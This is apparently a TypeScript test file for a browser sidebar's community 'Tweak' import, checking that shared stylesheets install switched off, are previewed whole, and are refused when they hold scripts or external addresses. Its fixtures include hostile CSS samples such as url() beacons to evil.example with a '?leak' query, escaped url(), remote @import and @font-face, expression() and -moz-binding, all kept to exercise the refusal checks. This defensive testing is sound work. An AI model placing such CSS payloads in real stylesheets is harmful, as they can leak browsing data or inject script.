// The community Tweak: what is shown before it is installed (whole, with its site and its author), and the rule that it comes in switched off.

import { describe, expect, it } from 'vitest'
import { communityPreview, communityPreviewText } from './boost-community'
import { COMMUNITY_CSS_MAX, COMMUNITY_FILE_MAX_BYTES, SHARE_FILE_MAX_BYTES, isCommunityFilePath, parseBoostFile, parseBoostFiles, shareRefusalMessage, type ShareRefusal, type SharedBoost } from './boost-share'
import { frenchSpaces } from './french-typography'
import { setLanguage, t } from './i18n'
import { NEUTRAL_TINT, type SidebarState } from './model'
import { createInitialState, normalize, reduce, type Action, type Ctx } from './sidebar'

setLanguage('fr')

let counter = 0
const ctx = (): Ctx => ({ now: 1, newId: () => `generated-${++counter}` })
const start = (settings: Partial<SidebarState['settings']> = {}): SidebarState => {
  const initial = createInitialState(ctx())
  return { ...initial, settings: { ...initial.settings, ...settings } }
}
const run = (state: SidebarState, ...actions: Action[]): SidebarState => actions.reduce((s, a) => reduce(s, a, ctx()), state)

const ABOUT = { description: 'A calmer reading column.', author: 'Alice', license: 'CC0-1.0' }
const community = (over: Partial<SharedBoost> = {}): SharedBoost => ({ name: 'Colonne calme', host: 'example.com', css: 'body { max-width: 40em; margin: auto }', js: '', zoom: 1.2, zap: ['#ad'], tint: NEUTRAL_TINT, about: ABOUT, ...over })
const fileOf = (boost: Record<string, unknown>): string => JSON.stringify({ format: 1, kind: 'boost', boost })
const importCommunity = (state: SidebarState, boost: SharedBoost, id = 'community-1'): SidebarState => run(state, { type: 'boost/import', id, boost, profile: 'community' })

describe('boost/import with the community profile', () => {
  it('installs the Tweak switched OFF, with everything the file held that a Tweak keeps', () => {
    const state = importCommunity(start(), community())
    expect(state.boosts).toEqual([{ id: 'community-1', name: 'Colonne calme', host: 'example.com', enabled: false, css: 'body { max-width: 40em; margin: auto }', js: '', zoom: 1.2, zap: ['#ad'], tint: NEUTRAL_TINT }])
  })

  it('comes in switched off even when the Tweak says it is on', () => {
    const state = run(start(), { type: 'boost/import', id: 'c', boost: { ...community(), enabled: true } as unknown as SharedBoost, profile: 'community' })
    expect(state.boosts[0]).toMatchObject({ enabled: false })
  })

  it('leaves a Tweak of one’s own as it was: switched on', () => {
    expect(run(start(), { type: 'boost/import', id: 'own', boost: community() }).boosts[0]).toMatchObject({ enabled: true })
    expect(run(start(), { type: 'boost/import', id: 'own', boost: community(), profile: 'own' }).boosts[0]).toMatchObject({ enabled: true })
  })

  it('reads a profile that is not exactly `own` as the community one: a doubtful profile fails closed', () => {
    for (const profile of ['community', 'COMMUNITY', 'x', '', null, 0, false, {}] as unknown[]) {
      const state = run(start(), { type: 'boost/import', id: 'c', boost: community(), profile: profile as 'community' })
      expect(state.boosts[0], JSON.stringify(profile)).toMatchObject({ enabled: false })
    }
  })

  it('reads the Tweak again with the stricter profile, and installs nothing that a community file may not hold', () => {
    const base = start()
    const refused: Array<[string, Partial<SharedBoost>]> = [
      ['a script', { js: 'document.title = "x"' }],
      ['a script of blanks', { js: ' ' }],
      ['a stylesheet over the community limit', { css: `a{}${' '.repeat(COMMUNITY_CSS_MAX)}` }],
      ['no about block', { about: undefined }],
      ['an about block without author', { about: { description: 'd', license: 'MIT' } }],
      ['a licence off the list', { about: { ...ABOUT, license: 'Proprietary' } }],
      ['no name', { name: '' }]
    ]
    for (const [what, over] of refused) expect(importCommunity(base, community(over)), what).toBe(base)
  })

  it('refuses an address in the CSS, as every file does', () => {
    const base = start()
    const hostile = [
      '@import url(https://evil.example/x.css);',
      'a { background: url(https://evil.example/?leak) }',
      'a { background: u\\72l(https://evil.example/) }',
      'a { background: image-set("https://evil.example/a.png" 1x) }',
      'a { width: expression(alert(1)) }',
      'a { -moz-binding: url(x) }'
    ]
    for (const css of hostile) expect(importCommunity(base, community({ css })), css).toBe(base)
  })

  it('takes nothing when sharing is switched off, as for a file of one’s own', () => {
    const off = start({ boostSharing: false })
    expect(importCommunity(off, community())).toBe(off)
  })

  it('keeps the Tweaks that were there, and adds a number to a name the site already has', () => {
    let state = importCommunity(start(), community(), 'a')
    state = importCommunity(state, community(), 'b')
    expect(state.boosts.map((b) => [b.name, b.enabled])).toEqual([['Colonne calme', false], ['Colonne calme (2)', false]])
  })

  it('leaves the person free to turn it on afterwards, like any Tweak', () => {
    const installed = importCommunity(start(), community())
    const on = run(installed, { type: 'boost/save', boost: { ...installed.boosts[0]!, enabled: true } })
    expect(on.boosts[0]).toMatchObject({ id: 'community-1', enabled: true })
  })

  it('gives a state that normalizes to itself, and does not store the about block', () => {
    const state = importCommunity(start(), community())
    expect(state.boosts[0]).not.toHaveProperty('about')
    expect(normalize(JSON.parse(JSON.stringify(state)))).toEqual(state)
  })
})

describe('the preview of a community Tweak', () => {
  const read = (over: Record<string, unknown> = {}): SharedBoost => {
    const parsed = parseBoostFile(fileOf({ name: 'Colonne calme', host: 'example.com', css: 'body { margin: auto }', zoom: 1.2, zap: ['#ad'], about: ABOUT, ...over }), 'community')
    if (!parsed.ok) throw new Error(`refused: ${JSON.stringify(parsed)}`)
    return parsed.boost
  }

  it('says whom it is from, the site it targets with its subdomains, what it changes, and that it starts switched off', () => {
    const preview = communityPreview(read())!
    expect(preview).toMatchObject({ name: 'Colonne calme', about: ABOUT, sites: { host: 'example.com', subdomains: true }, startsEnabled: false, warnings: [] })
    expect(preview.changes).toHaveLength(3)
    expect(preview.changes.join('\n')).toContain('1 ligne')
  })

  it('holds the whole stylesheet, never an excerpt: the longest a community file may have is shown to the last character', () => {
    const rule = (n: number): string => `.a${n} { color: #123456 }\n`
    let css = ''
    for (let n = 0; css.length + rule(n).length <= COMMUNITY_CSS_MAX; n++) css += rule(n)
    expect(css.length).toBeGreaterThan(COMMUNITY_CSS_MAX - 40)
    const preview = communityPreview(read({ css }))!
    expect(preview.css).toBe(css)
    expect(preview.cssLines).toBe(css.trimEnd().split('\n').length)
    expect(preview.cssLines).toBeGreaterThan(8)
    // The text form of the preview carries it whole too, to its last rule.
    expect(communityPreviewText(preview)).toContain(css)
    expect(communityPreviewText(preview)).toContain(rule(preview.cssLines - 1).trim())
  })

  it('names the author, the licence, the site and the rule of the switch in its text', () => {
    const text = communityPreviewText(communityPreview(read())!)
    expect(text).toContain('example.com')
    expect(text).toContain('Alice')
    expect(text).toContain('CC0-1.0')
    expect(text).toContain('A calmer reading column.')
    expect(text).toContain(t('boostshare.communaute-installee-desactivee-a-activer-apres-lecture'))
    expect(text).toContain(t('boostshare.ce-fichier-ne-declenche-aucune-requete-le-css-est'))
  })

  it('has no line about a script: a community Tweak has none', () => {
    const text = communityPreviewText(communityPreview(read())!)
    expect(text).not.toMatch(/javascript/i)
  })

  it('is refused (null) for a Tweak that was not read with the community profile, so that it is never shown as one', () => {
    expect(communityPreview(community({ js: 'a()' }))).toBeNull()
    expect(communityPreview(community({ about: undefined }))).toBeNull()
    expect(communityPreview(community({ about: { description: 'd', author: 'a' } }))).toBeNull()
  })

  it('warns of an invisible character in the stylesheet, with the line to read again', () => {
    const preview = communityPreview(read({ css: `a { color: red }\nb { color: red${String.fromCharCode(0x200b)} }` }))!
    expect(preview.warnings).toEqual([t('boostshare.le-css-contient-des-caracteres-invisibles-ligne-line', { line: 2 })])
    expect(communityPreviewText(preview)).toContain(preview.warnings[0]!)
  })
})

describe('the path of a dropped file', () => {
  it('is an absolute path with the extension of a Tweak file, and nothing else', () => {
    expect(isCommunityFilePath('/Users/a/dark.lucium-boost')).toBe(true)
    expect(isCommunityFilePath('C:\\Users\\a\\dark.lucium-boost')).toBe(true)
    for (const path of [undefined, null, 5, '', 'dark.lucium-boost', '/tmp/dark.json', '/tmp/dark.lucium-boost\u0000.json', '/tmp/x.lucium-boost\n']) expect(isCommunityFilePath(path), String(path)).toBe(false)
  })
})

describe('what a community file is refused for, each with its own reason', () => {
  const MOTIF = frenchSpaces('Ce fichier contient du JavaScript ou une adresse externe : il ne peut pas être importé.')
  const refusalOf = (text: string): ShareRefusal => {
    const result = parseBoostFile(text, 'community')
    if (result.ok) throw new Error('read, but it should be refused')
    return result
  }
  const withCss = (css: string): string => fileOf({ name: 'x', host: 'example.com', css, about: ABOUT })

  it.each([
    ['an address in url()', 'a { background: url(https://evil.example/?leak) }'],
    ['an address in url() that is a data: one (no url() at all is taken, stricter than a list)', 'a { background: url(data:image/png;base64,AAAA) }'],
    ['an address in an escaped url()', 'a { background: u\\72l(https://evil.example/) }'],
    ['an @import', '@import "https://evil.example/x.css";'],
    ['an @import url()', '@import url(https://evil.example/x.css);'],
    ['a remote @font-face', '@font-face { font-family: X; src: url(https://evil.example/x.woff2) }'],
    ['an image-set()', 'a { background: image-set("https://evil.example/a.png" 1x) }'],
    ['an attribute read as an address', 'a { background: attr(href type(<url>)) }'],
    ['a script in the CSS (expression)', 'a { width: expression(alert(1)) }'],
    ['a script in the CSS (behavior)', 'a { behavior: url(x.htc) }'],
    ['a script in the CSS (-moz-binding)', 'a { -moz-binding: url(x) }']
  ])('says "JavaScript or an external address" for %s', (_what, css) => {
    const refusal = refusalOf(withCss(css))
    expect(refusal).toMatchObject({ reason: 'external-in-community-file', field: 'css' })
    expect(shareRefusalMessage(refusal)).toBe(MOTIF)
  })

  it('says the same sentence for a script in the file', () => {
    const refusal = refusalOf(fileOf({ name: 'x', host: 'example.com', js: 'alert(1)', about: ABOUT }))
    expect(refusal.reason).toBe('js-in-community-file')
    expect(shareRefusalMessage(refusal)).toBe(MOTIF)
  })

  it('keeps a font that is on the machine: local() loads nothing', () => {
    expect(parseBoostFile(withCss('@font-face { font-family: X; src: local("Helvetica") }'), 'community').ok).toBe(true)
  })

  it('does not mix that reason with “not a Tweak of Lucium” or “too heavy”', () => {
    const notAShare = refusalOf(JSON.stringify({ hello: 'world' }))
    const notJson = refusalOf('hello')
    const heavy = refusalOf(`${withCss('a { color: red }')}${' '.repeat(COMMUNITY_FILE_MAX_BYTES)}`)
    expect([notAShare.reason, notJson.reason, heavy.reason]).toEqual(['not-a-share', 'not-json', 'too-large'])
    for (const refusal of [notAShare, notJson, heavy]) expect(shareRefusalMessage(refusal)).not.toBe(MOTIF)
  })

  it('keeps the rule of the stylesheet for a file of one’s own', () => {
    const own = parseBoostFile(JSON.stringify({ format: 1, kind: 'boost', boost: { name: 'x', host: 'example.com', css: '@import "https://evil.example/x.css";' } }))
    expect(own).toMatchObject({ ok: false, reason: 'css-forbidden', rule: 'import' })
  })

  it('refuses a file of more than 200 KB with the size it passed, and takes one of exactly 200 KB, where a file of one’s own may be bigger', () => {
    expect(COMMUNITY_FILE_MAX_BYTES).toBe(200 * 1024)
    const base = withCss('a { color: red }')
    const padded = (bytes: number): string => `${base}${' '.repeat(bytes - new TextEncoder().encode(base).length)}`
    expect(parseBoostFile(padded(COMMUNITY_FILE_MAX_BYTES), 'community').ok).toBe(true)
    const over = refusalOf(padded(COMMUNITY_FILE_MAX_BYTES + 1))
    expect(over).toMatchObject({ reason: 'too-large', max: COMMUNITY_FILE_MAX_BYTES })
    expect(shareRefusalMessage(over)).toContain('200')
    // Whatever size the caller allows (a file of all the Tweaks is read up to 8 MB), a community file stays at 200 KB.
    expect(parseBoostFiles(padded(COMMUNITY_FILE_MAX_BYTES + 1), 'community')).toMatchObject({ ok: false, reason: 'too-large' })
    expect(parseBoostFile(padded(SHARE_FILE_MAX_BYTES - 1)).ok).toBe(true)
    expect(parseBoostFile(padded(SHARE_FILE_MAX_BYTES + 1))).toMatchObject({ ok: false, reason: 'too-large', max: SHARE_FILE_MAX_BYTES })
  })

  it('has no way to aim at every site or at more than one: “*” is no site, and a file of several Tweaks is refused', () => {
    expect(parseBoostFile(fileOf({ name: 'x', host: '*', css: '', about: ABOUT }), 'community')).toMatchObject({ ok: false, reason: 'host-invalid' })
    expect(parseBoostFile(fileOf({ name: 'x', host: '*.example.com', css: '', about: ABOUT }), 'community')).toMatchObject({ ok: false, reason: 'host-invalid' })
    const many = JSON.stringify({ format: 1, kind: 'boosts', boosts: Array.from({ length: 21 }, (_, n) => ({ name: `s${n}`, host: `site${n}.example.com`, css: '', about: ABOUT })) })
    expect(parseBoostFiles(many, 'community')).toMatchObject({ ok: false, reason: 'bundle-in-community-file' })
  })
})
